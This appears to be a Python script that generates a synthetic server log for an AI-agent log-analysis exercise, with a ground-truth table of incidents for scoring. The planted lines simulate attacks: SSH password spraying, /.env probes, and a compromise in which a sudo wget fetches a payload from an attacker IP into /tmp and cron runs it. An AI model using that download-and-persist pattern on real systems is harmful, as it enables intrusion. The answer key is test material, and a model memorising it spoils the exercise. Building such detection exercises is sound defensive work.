"""A long, deterministic log for the context-management exercise: ~4,000 lines (≈ 400 KB, ≈ 100k tokens) of
realistic noise with seven incidents hidden in it, written to 03-MCP/data/large.log so ops-mcp's tools can read it.

    uv run python 06-deep-agents/make_log.py        (idempotent: same seed, same file)

INCIDENTS is the ground truth research.py scores a long-task report against.
"""
import random
from datetime import datetime, timedelta
from pathlib import Path

DATA = Path(__file__).parent.parent / "03-MCP" / "data"
OUT = DATA / "large.log"
DAY = datetime(2026, 11, 24)

# attacker IP -> what a good brief says about it. "benign" entries are distractors that must not be called attacks.
INCIDENTS = {
    "203.0.113.45": "SSH password guessing against web01, no success (from sample.log)",
    "198.51.100.7": "db01 compromise: guessing, accepted password for postgres, sudo curl of a script (from sample.log)",
    "192.0.2.88": "web probes for /wp-login.php and /.env on web01, all 404 (from sample.log)",
    "198.51.100.23": "web02 served /.env with 200 after 404 probes: data exposure",
    "192.0.2.150": "password spraying: one password tried against many accounts on web02 and db01, no success",
    "203.0.113.77": "web02 compromise: failed logins then accepted password for backup, wget of a payload, cron persistence",
}
BENIGN = {"10.0.4.12": "CI runner deploy logins", "10.0.5.31": "alice mistypes her password once, then logs in"}


def ts(t: datetime) -> str:
    return t.strftime("%Y-%m-%dT%H:%M:%SZ")


def noise(rng: random.Random, n: int) -> list[tuple[datetime, str]]:
    customers = [f"198.18.{rng.randint(0, 255)}.{rng.randint(1, 254)}" for _ in range(60)]
    paths = ["/", "/api/orders", "/api/orders/1842", "/static/app.js", "/static/app.css", "/login", "/health",
             "/api/search?q=boots", "/images/logo.png", "/api/cart"]
    out = []
    for _ in range(n):
        t = DAY + timedelta(seconds=rng.randint(0, 86399))
        kind = rng.random()
        host = rng.choice(["web01", "web02"])
        if kind < 0.70:
            ip, path = rng.choice(customers), rng.choice(paths)
            code = rng.choices([200, 304, 404], [90, 7, 3])[0] if path != "/health" else 200
            out.append((t, f"host={host} nginx: {ip} \"GET {path} HTTP/1.1\" {code}"))
        elif kind < 0.85:
            job = rng.choice(["/usr/local/bin/backup-db.sh", "/usr/lib/sysstat/sa1 1 1", "run-parts /etc/cron.hourly"])
            out.append((t, f"host={rng.choice(['web01', 'web02', 'db01'])} CRON[{rng.randint(3000, 9999)}]: (root) CMD ({job})"))
        elif kind < 0.95:
            unit = rng.choice(["logrotate.service", "apt-daily.service", "certbot.timer", "node-exporter.service"])
            out.append((t, f"host={rng.choice(['web01', 'web02', 'db01'])} systemd[1]: Started {unit}."))
        else:
            out.append((t, f"host={host} sshd[{rng.randint(3000, 9999)}]: Accepted publickey for deploy from 10.0.4.12 "
                           f"port {rng.randint(40000, 49999)} ssh2"))
    return out


def incidents(rng: random.Random) -> list[tuple[datetime, str]]:
    out = []
    for line in (DATA / "sample.log").read_text().splitlines():  # the four known incidents, unchanged
        out.append((datetime.strptime(line[:20], "%Y-%m-%dT%H:%M:%SZ"), line[21:]))
    t = DAY + timedelta(hours=11, minutes=42)  # 198.51.100.23: probes, then .env served
    for i, (path, code) in enumerate([("/.git/config", 404), ("/backup.zip", 404), ("/config.php.bak", 404), ("/.env", 200)]):
        out.append((t + timedelta(seconds=3 * i), f"host=web02 nginx: 198.51.100.23 \"GET {path} HTTP/1.1\" {code}"))
    t = DAY + timedelta(hours=14, minutes=5)  # 192.0.2.150: spraying, one attempt per account, two hosts
    for i, user in enumerate(["admin", "oracle", "postgres", "ubuntu", "test", "git", "jenkins", "backup", "www-data",
                              "ftp", "support", "mysql", "user", "guest", "deploy", "pi", "ec2-user", "centos"]):
        host = "web02" if i % 2 else "db01"
        out.append((t + timedelta(seconds=40 * i), f"host={host} sshd[{5100 + i}]: Failed password for "
                                                    f"{'invalid user ' if user in ('test', 'pi', 'guest') else ''}{user} "
                                                    f"from 192.0.2.150 port {52000 + i} ssh2"))
    t = DAY + timedelta(hours=19, minutes=30)  # 203.0.113.77: guessing, success, payload, persistence
    for i in range(3):
        out.append((t + timedelta(seconds=5 * i), f"host=web02 sshd[6201]: Failed password for backup from 203.0.113.77 port {60300 + i} ssh2"))
    out += [
        (t + timedelta(minutes=2), "host=web02 sshd[6210]: Accepted password for backup from 203.0.113.77 port 60311 ssh2"),
        (t + timedelta(minutes=3), "host=web02 sudo: backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; "
                                   "COMMAND=/usr/bin/wget -q http://203.0.113.77/m -O /tmp/.m"),
        (t + timedelta(minutes=4), "host=web02 crontab[6230]: (root) REPLACE (root)"),
        (t + timedelta(minutes=5), "host=web02 CRON[6244]: (root) CMD (/tmp/.m)"),
    ]
    t = DAY + timedelta(hours=10, minutes=15)  # 10.0.5.31: alice mistypes once, then logs in (benign)
    out += [(t, "host=web01 sshd[4410]: Failed password for alice from 10.0.5.31 port 51010 ssh2"),
            (t + timedelta(seconds=6), "host=web01 sshd[4410]: Accepted password for alice from 10.0.5.31 port 51010 ssh2")]
    return out


def build(seed: int = 7, noise_lines: int = 3950) -> str:
    rng = random.Random(seed)
    lines = sorted(noise(rng, noise_lines) + incidents(rng), key=lambda x: x[0])
    return "\n".join(f"{ts(t)} {rest}" for t, rest in lines) + "\n"


if __name__ == "__main__":
    text = build()
    OUT.write_text(text)
    assert build() == text, "not deterministic"
    assert all(ip in text for ip in [*INCIDENTS, *BENIGN])
    assert (DATA / "sample.log").read_text().splitlines()[0] in text.splitlines()
    print(f"wrote {OUT}: {text.count(chr(10)):,} lines, {len(text):,} chars (≈ {len(text) // 4:,} tokens)")
